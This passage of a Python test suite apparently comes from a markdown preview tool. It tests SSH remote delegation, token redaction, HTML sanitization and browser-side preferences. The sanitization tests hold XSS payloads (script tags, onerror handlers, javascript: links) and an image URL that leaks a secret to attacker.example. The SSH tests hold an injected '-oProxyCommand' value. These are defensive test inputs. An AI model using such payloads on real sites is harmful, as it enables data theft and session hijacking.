        payload_dry = dict(payload, dry_run=True)
        with mock.patch.object(open_preview, "_ensure_server", return_value=(49626, "tok123", {})), \
                mock.patch.object(open_preview, "_open_url_via_rex") as m_open_dry, \
                mock.patch.object(sys, "stdout", buf2):
            rc2 = open_preview.main([json.dumps(payload_dry)])
        self.assertEqual(rc2, 0)
        self.assertNotIn("opened_via", json.loads(buf2.getvalue()))
        m_open_dry.assert_not_called()


class TestRemoteDelegation(unittest.TestCase):
    def test_parse_ssh_endpoint_validation(self):
        self.assertEqual(
            open_preview._parse_ssh_endpoint("ssh://alice@192.0.2.10"),
            ("alice@192.0.2.10", None),
        )
        self.assertEqual(
            open_preview._parse_ssh_endpoint("ssh://alice@box.local:2222"),
            ("alice@box.local", 2222),
        )
        for bad in (
            "https://example.com",
            "ssh://-oProxyCommand=bad@host",
            "ssh://user@-host",
            "ssh://",
        ):
            with self.assertRaises(RuntimeError):
                open_preview._parse_ssh_endpoint(bad)

    def test_delegate_remote_preview_and_stdin_mode(self):
        import io

        captured = {}

        def _fake_local_rex(exe, method, params=None):
            if method == "hosts.list":
                return {
                    "hosts": [
                        {
                            "id": "host:1",
                            "label": "server-b",
                            "endpoints": ["ssh://alice@192.0.2.10:2202"],
                        }
                    ]
                }
            if method == "client.inspect":
                return {
                    "client": {
                        "info": {"kind": "app", "platform": "macos", "label": "client-a"}
                    }
                }
            raise AssertionError(f"unexpected method: {method}")

        def _fake_ssh(argv, **kwargs):
            captured["argv"] = argv
            captured["stdin"] = json.loads(kwargs["input"])
            return subprocess.CompletedProcess(
                argv,
                0,
                stdout=json.dumps({
                    "mode": "view",
                    "url": "http://127.0.0.1:49626/view?token=abc",
                    "opened_via": "rex_open",
                }),
                stderr="",
            )

        payload = {
            "mode": "pane",
            "remote_server": "server-b",
            "local_client_id": "client:local-1",
            "pandoc": "/local/only/pandoc",
            "rex_bin": "/local/rex",
            "title": "hello",
        }
        buf = io.StringIO()
        with mock.patch.object(open_preview, "_resolve_rex_bin", return_value="/local/rex"), \
                mock.patch.object(open_preview, "_local_rex_json", side_effect=_fake_local_rex), \
                mock.patch.object(open_preview.shutil, "which", return_value="/usr/bin/ssh"), \
                mock.patch.object(open_preview.subprocess, "run", side_effect=_fake_ssh), \
                mock.patch.object(open_preview, "_ensure_server") as m_ensure, \
                mock.patch.object(sys, "stdin", io.StringIO(json.dumps(payload))), \
                mock.patch.object(sys, "stdout", buf):
            rc = open_preview.main(["-"])

        self.assertEqual(rc, 0)
        m_ensure.assert_not_called()
        out = json.loads(buf.getvalue())
        self.assertEqual(out["opened_via"], "rex_open")
        self.assertEqual(out["remote_server"], "server-b")
        self.assertIn("-p", captured["argv"])
        self.assertIn("2202", captured["argv"])
        self.assertIn("alice@192.0.2.10", captured["argv"])
        self.assertIn("XDG_CONFIG_HOME", captured["argv"][-1])
        self.assertIn("command -v python3", captured["argv"][-1])
        self.assertEqual(captured["stdin"]["open_client_id"], "client-a")
        self.assertTrue(captured["stdin"]["return_url"])
        self.assertNotIn("pandoc", captured["stdin"])
        self.assertNotIn("remote_server", captured["stdin"])
        self.assertNotIn("local_client_id", captured["stdin"])
        self.assertNotIn("rex_bin", captured["stdin"])

    def test_delegate_remote_missing_label_and_token_redaction(self):
        def _no_label(exe, method, params=None):
            if method == "hosts.list":
                return {"hosts": [{"id": "host:1", "label": "server-b", "endpoints": ["ssh://alice@192.0.2.10"]}]}
            return {"client": {"info": {"kind": "app", "platform": "macos"}}}

        with mock.patch.object(open_preview, "_resolve_rex_bin", return_value="/local/rex"), \
                mock.patch.object(open_preview, "_local_rex_json", side_effect=_no_label):
            with self.assertRaises(RuntimeError) as ctx:
                open_preview._delegate_remote_preview(
                    {"mode": "index", "local_client_id": "client:1"}, "server-b", dry_run=False
                )
        self.assertIn("Label", str(ctx.exception))

        self.assertEqual(
            open_preview._redact_token("http://127.0.0.1:49626/view?token=supersecret&agent=agy"),
            "http://127.0.0.1:49626/view?token=<redacted>&agent=agy",
        )

        # Non-desktop clients (CLI / iOS) fail with an accurate message instead of blaming remote version.
        def _cli_client(exe, method, params=None):
            if method == "hosts.list":
                return {"hosts": [{"id": "host:1", "label": "server-b", "endpoints": ["ssh://alice@192.0.2.10"]}]}
            return {"client": {"info": {"kind": "cli", "platform": "macos"}}}

        with mock.patch.object(open_preview, "_resolve_rex_bin", return_value="/local/rex"), \
                mock.patch.object(open_preview, "_local_rex_json", side_effect=_cli_client):
            with self.assertRaises(RuntimeError) as ctx_cli:
                open_preview._delegate_remote_preview(
                    {"mode": "index", "local_client_id": "client:1"}, "server-b", dry_run=False
                )
        self.assertIn("desktop Rex app clients only", str(ctx_cli.exception))


class TestHtmlSanitization(unittest.TestCase):
    def test_render_markdown_neutralizes_xss_and_preserves_safe_features(self):
        dangerous = (
            "<script>alert(1)</script>\n\n"
            '<div class="sheet-backdrop open" id="service-sheet">fake</div>\n\n'
            '</div></section><a href="https://evil.example" class="btn">Refresh</a>\n\n'
            "<img src=x onerror=alert(1)>\n\n"
            "![leak](https://attacker.example/leak?q=SECRET)\n\n"
            "[bad1](javascript:alert(1)) [bad2](&#106;avascript:alert(1)) "
            "[bad3](data:text/html,<script>alert(1)</script>) "
            "[good](https://example.com) [mail](mailto:hi@example.com)\n\n"
            "$x^2 + y^2$\n\n"
            "| a | b |\n| :--- | ---: |\n| 1 | 2 |\n"
        )
        rendered = server._render_markdown(dangerous)
        self.assertNotIn("<script>", rendered.lower())
        self.assertIn("&lt;script&gt;", rendered)
        self.assertNotIn("<div", rendered.lower())
        self.assertIn('&lt;div class="sheet-backdrop open" id="service-sheet"&gt;', rendered)
        self.assertNotIn("<img", rendered.lower())
        self.assertIn("&lt;img src=x onerror=alert(1)&gt;", rendered)
        self.assertIsNone(re.search(r"<[^>]*\bonerror\s*=", rendered, re.I))
        self.assertIn("[Image: leak]", rendered)
        self.assertNotIn("javascript:", rendered.lower())
        self.assertNotIn("data:text/html", rendered.lower())
        self.assertIn('href="https://example.com"', rendered)
        self.assertIn('rel="noopener noreferrer"', rendered)
        self.assertIn('href="mailto:hi@example.com"', rendered)
        self.assertIn("<math", rendered)
        self.assertIn('style="text-align: left;"', rendered)

    def test_sanitize_html_strips_unsafe_style_and_attrs(self):
        raw = '<p id="btn-service" class="btn sourceCode" style="background:url(javascript:alert(1))" onclick="evil()">hi</p>'
        out = server._sanitize_html(raw)
        self.assertEqual(out, '<p class="sourceCode">hi</p>')
        self.assertEqual(
            server._sanitize_html("<div><p>unclosed"),
            "<div><p>unclosed</p></div>",
        )
        self.assertEqual(
            server._sanitize_html("</div><span>ok</span>"),
            "&lt;/div&gt;<span>ok</span>",
        )
        self.assertEqual(
            server._sanitize_html('<input type="text" value="x">'),
            '&lt;input type=&quot;text&quot; value=&quot;x&quot;&gt;',
        )
        self.assertEqual(
            server._sanitize_html('<input type="checkbox" checked="">'),
            '<input type="checkbox" checked="" disabled="" />',
        )

    def test_local_storage_prefs_js(self):
        node_bin = shutil.which("node")
        if not node_bin:
            self.skipTest("node not available")
        harness = r"""
const fs = require('fs');
const vm = require('vm');
const js = fs.readFileSync(process.argv[2], 'utf8');
const store = {};
const mkEl = (tag, attrs = {}) => {
  const listeners = {};
  const cls = new Set();
  return {
    tagName: tag.toUpperCase(),
    textContent: '',
    innerHTML: '',
    disabled: false,
    href: '',
    checked: false,
    value: '',
    style: {},
    parentElement: { style: {} },
    children: [],
    classList: {
      add: (c) => cls.add(c),
      remove: (c) => cls.delete(c),
      toggle: (c, on) => on === undefined ? (cls.has(c) ? (cls.delete(c), false) : (cls.add(c), true)) : (on ? cls.add(c) : cls.delete(c)),
      contains: (c) => cls.has(c),
    },
    getAttribute: (k) => k in attrs ? attrs[k] : null,
    setAttribute: (k, v) => { attrs[k] = String(v); },
    hasAttribute: (k) => k in attrs,
    addEventListener: (ev, fn) => { (listeners[ev] ||= []).push(fn); },
    dispatch: async (ev, e = {}) => { for (const fn of (listeners[ev] || [])) await fn(e); },
    querySelectorAll: () => [],
    querySelector: () => null,
    prepend: () => {},
    appendChild: () => {},
    replaceChildren: () => {},
    closest: () => null,
    getBoundingClientRect: () => ({ top: 100 }),
    focus: () => {},
    select: () => {},
  };
};
const procBtn = mkEl('button');
const openBtn = mkEl('button');
const tmplStd = mkEl('button', { 'data-tmpl': 'standard' }); tmplStd.textContent = 'Standard';
const tmplClean = mkEl('button', { 'data-tmpl': 'clean' }); tmplClean.textContent = 'Clean';
const scopeOne = mkEl('button', { 'data-scope': 'one' });
const scopeAll = mkEl('button', { 'data-scope': 'all' });
const mdSheet = mkEl('div');
mdSheet.querySelectorAll = (sel) => sel === '[data-tmpl]' ? [tmplStd, tmplClean] : (sel === '[data-scope]' ? [scopeOne, scopeAll] : []);
mdSheet.querySelector = (sel) => sel.includes('clean') ? tmplClean : tmplStd;
const viewAllLink = mkEl('a', { 'data-view': 'all' });
const optThinking = mkEl('input');
const optTools = mkEl('input');
const optRedact = mkEl('input');

const els = {
  'btn-process': procBtn,
  'md-sheet': mdSheet,
  'btn-copy-md': openBtn,
  'md-preview': mkEl('pre'),
  'md-stats': mkEl('span'),
  'tmpl-desc': mkEl('p'),
  'btn-md-copy-now': mkEl('button'),
  'btn-md-download': mkEl('a'),
  'opt-thinking': optThinking,
  'opt-tools': optTools,
  'opt-redact': optRedact,
  'secret-badge': mkEl('span'),
  'opt-row-proc': mkEl('span'),
  'toast': mkEl('div'),
};
const bodyCls = new Set();
const ctx = {
  window: {
    __REX_PREVIEW__: { exportBaseUrl: '/api/export.md?token=t', viewMode: 'one', curTurn: 2 },
    __REX_I18N__: { tmpl_desc_standard: 's', tmpl_desc_clean: 'c', tmpl_desc_obsidian: 'o', tmpl_desc_handoff: 'h', preview_stats: '{lines}', copied_template: '{name}', preview_failed: 'fail' },
    scrollY: 0, innerHeight: 800, isSecureContext: true,
    addEventListener: () => {},
  },
  document: {
    hidden: false,
    body: { classList: { add: (c) => bodyCls.add(c), remove: (c) => bodyCls.delete(c), toggle: (c, on) => on ? bodyCls.add(c) : bodyCls.delete(c), contains: (c) => bodyCls.has(c) } },
    getElementById: (id) => els[id] || null,
    querySelectorAll: (sel) => sel === '.doc-actions .segmented a[data-view]' ? [viewAllLink] : [],
    querySelector: () => null,
    createElement: (tag) => mkEl(tag),
    addEventListener: () => {},
    execCommand: () => true,
  },
  navigator: { clipboard: { writeText: async () => {} } },
  localStorage: { getItem: (k) => (k in store ? store[k] : null), setItem: (k, v) => { store[k] = String(v); } },
  sessionStorage: { getItem: () => { throw new Error('sessionStorage must not be used'); }, setItem: () => { throw new Error('sessionStorage must not be used'); } },
  getComputedStyle: () => ({ top: '0', transform: 'none', overflowY: 'visible' }),
  matchMedia: () => ({ matches: false }),
  MutationObserver: class { observe() {} },
  ResizeObserver: class { observe() {} },
  fetch: async () => ({ ok: true, json: async () => ({ markdown: 'MD', lines: 1, chars: 2, approx_tokens: 1, secrets_found: 0, redacted: false }) }),
  setTimeout, clearTimeout,
  URL, URLSearchParams, console,
};
vm.runInNewContext(js, ctx);
(async () => {
  // Manual process toggle writes localStorage.
  await procBtn.dispatch('click');
  if (store.rex_md_preview_process !== '1') throw new Error('process mode not saved to localStorage');

  // View preference persists to localStorage.
  await viewAllLink.dispatch('click');
  if (store.rex_md_preview_view !== 'all') throw new Error('view mode not saved to localStorage');

  // Export preferences persist across reopening the share sheet.
  await openBtn.dispatch('click');
  optThinking.checked = false;
  await optThinking.dispatch('change');
  optTools.checked = false;
  await optTools.dispatch('change');
  optRedact.checked = true;
  await optRedact.dispatch('change');
  await scopeAll.dispatch('click');
  optThinking.checked = true;
  optTools.checked = true;
  optRedact.checked = false;
  await openBtn.dispatch('click');
  if (optThinking.checked !== false || optTools.checked !== false || optRedact.checked !== true) {
    throw new Error('export checkbox preferences were not restored from localStorage');
  }
  if (!scopeAll.classList.contains('active')) throw new Error('export scope was not restored');
  // Switching to a different template applies its defaults and persists them.
  await tmplClean.dispatch('click');
  if (store.rex_md_preview_template !== 'clean') throw new Error('template not saved');
  if (store.rex_md_preview_export_thinking !== '0' || store.rex_md_preview_export_tools !== '0') {
    throw new Error('template switch defaults not persisted');
  }
})().catch((e) => { console.error(e); process.exit(1); });
"""
        with tempfile.TemporaryDirectory() as td:
            js_path = Path(td) / "page.js"
            h_path = Path(td) / "harness_prefs.js"
            js_path.write_text(server.PAGE_JS, encoding="utf-8")
            h_path.write_text(harness, encoding="utf-8")
            res = subprocess.run(
                [node_bin, str(h_path), str(js_path)],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                timeout=10,
            )
            self.assertEqual(res.returncode, 0, msg=res.stderr or res.stdout)

    def test_export_copy_disables_while_refresh_pending_or_failed(self):
        node_bin = shutil.which("node")
        if not node_bin:
            self.skipTest("node not available")
        harness = r"""
const fs = require('fs');
const vm = require('vm');
const js = fs.readFileSync(process.argv[2], 'utf8');
const mkEl = (tag, attrs = {}) => {
  const listeners = {};
  const cls = new Set();
  return {
    tagName: tag.toUpperCase(),
    textContent: '',
    innerHTML: '',
    disabled: false,
    href: '',
    checked: true,
    value: '',
    style: {},
    parentElement: { style: {} },
    children: [],
    classList: {
      add: (c) => cls.add(c),
      remove: (c) => cls.delete(c),
      toggle: (c, on) => on ? cls.add(c) : cls.delete(c),
      contains: (c) => cls.has(c),
    },
    getAttribute: (k) => attrs[k] || null,
    setAttribute: (k, v) => { attrs[k] = String(v); },
    hasAttribute: (k) => k in attrs,
    addEventListener: (ev, fn) => { (listeners[ev] ||= []).push(fn); },
    dispatch: async (ev, e = {}) => { for (const fn of (listeners[ev] || [])) await fn(e); },
    querySelectorAll: () => [],
    querySelector: () => null,
    prepend: () => {},
    appendChild: () => {},
    replaceChildren: () => {},
    closest: () => null,
    getBoundingClientRect: () => ({ top: 100 }),
    focus: () => {},
    select: () => {},
  };
};
const copyBtn = mkEl('button');
const openBtn = mkEl('button');
const tmplStd = mkEl('button', { 'data-tmpl': 'standard' }); tmplStd.textContent = 'Standard';
const tmplClean = mkEl('button', { 'data-tmpl': 'clean' }); tmplClean.textContent = 'Clean';
const mdSheet = mkEl('div');
mdSheet.querySelectorAll = (sel) => sel === '[data-tmpl]' ? [tmplStd, tmplClean] : [];
mdSheet.querySelector = (sel) => sel.includes('clean') ? tmplClean : tmplStd;
const els = {
  'md-sheet': mdSheet,
  'btn-copy-md': openBtn,
  'md-preview': mkEl('pre'),
  'md-stats': mkEl('span'),
  'tmpl-desc': mkEl('p'),
  'btn-md-copy-now': copyBtn,
  'btn-md-download': mkEl('a'),
  'opt-thinking': mkEl('input'),
  'opt-tools': mkEl('input'),
  'opt-redact': mkEl('input'),
  'secret-badge': mkEl('span'),
  'opt-row-proc': mkEl('span'),
  'toast': mkEl('div'),
};
const copied = [];
const resolvers = [];
const ctx = {
  window: {
    __REX_PREVIEW__: { exportBaseUrl: '/api/export.md?token=t', viewMode: 'all', curTurn: 1 },
    __REX_I18N__: { tmpl_desc_standard: 's', tmpl_desc_clean: 'c', tmpl_desc_obsidian: 'o', tmpl_desc_handoff: 'h', preview_stats: '{lines}', copied_template: '{name}', preview_failed: 'fail' },
    scrollY: 0, innerHeight: 800, isSecureContext: true,
    addEventListener: () => {},
  },
  document: {
    hidden: false,
    body: { classList: { add: () => {}, toggle: () => {}, contains: () => false } },
    getElementById: (id) => els[id] || null,
    querySelectorAll: () => [],
    querySelector: () => null,
    createElement: (tag) => mkEl(tag),
    addEventListener: () => {},
    execCommand: () => true,
  },
  navigator: { clipboard: { writeText: async (txt) => { copied.push(txt); } } },
  localStorage: { getItem: () => null, setItem: () => {} },
  sessionStorage: { getItem: () => null, setItem: () => {} },
  getComputedStyle: () => ({ top: '0', transform: 'none', overflowY: 'visible' }),
  matchMedia: () => ({ matches: false }),
  MutationObserver: class { observe() {} },
  ResizeObserver: class { observe() {} },
  fetch: () => new Promise((resolve, reject) => resolvers.push({ resolve, reject })),
  setTimeout, clearTimeout,
  URL, URLSearchParams, console,
};
vm.runInNewContext(js, ctx);
(async () => {
  await openBtn.dispatch('click');
  if (!copyBtn.disabled) throw new Error('expected disabled before first resolve');
  resolvers[0].resolve({ ok: true, json: async () => ({ markdown: 'STANDARD_MD', lines: 1, chars: 11, approx_tokens: 3, secrets_found: 0, redacted: false }) });
  await new Promise((r) => setTimeout(r, 10));
  if (copyBtn.disabled) throw new Error('expected enabled after first resolve');
  await tmplClean.dispatch('click');
  if (!copyBtn.disabled) throw new Error('expected disabled while clean refresh pending');
  await copyBtn.dispatch('click');
  if (copied.length !== 0) throw new Error('copied stale markdown: ' + JSON.stringify(copied));
  resolvers[1].resolve({ ok: false, json: async () => ({}) });
  await new Promise((r) => setTimeout(r, 10));
  if (!copyBtn.disabled) throw new Error('expected disabled after failed clean refresh');
  await copyBtn.dispatch('click');
  if (copied.length !== 0) throw new Error('copied stale markdown after failure');
})().catch((e) => { console.error(e); process.exit(1); });
"""
        with tempfile.TemporaryDirectory() as td:
            js_path = Path(td) / "page.js"
            h_path = Path(td) / "harness.js"
            js_path.write_text(server.PAGE_JS, encoding="utf-8")
            h_path.write_text(harness, encoding="utf-8")
            res = subprocess.run(
                [node_bin, str(h_path), str(js_path)],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                timeout=10,
            )
            self.assertEqual(res.returncode, 0, msg=res.stderr or res.stdout)


if __name__ == "__main__":
    unittest.main()
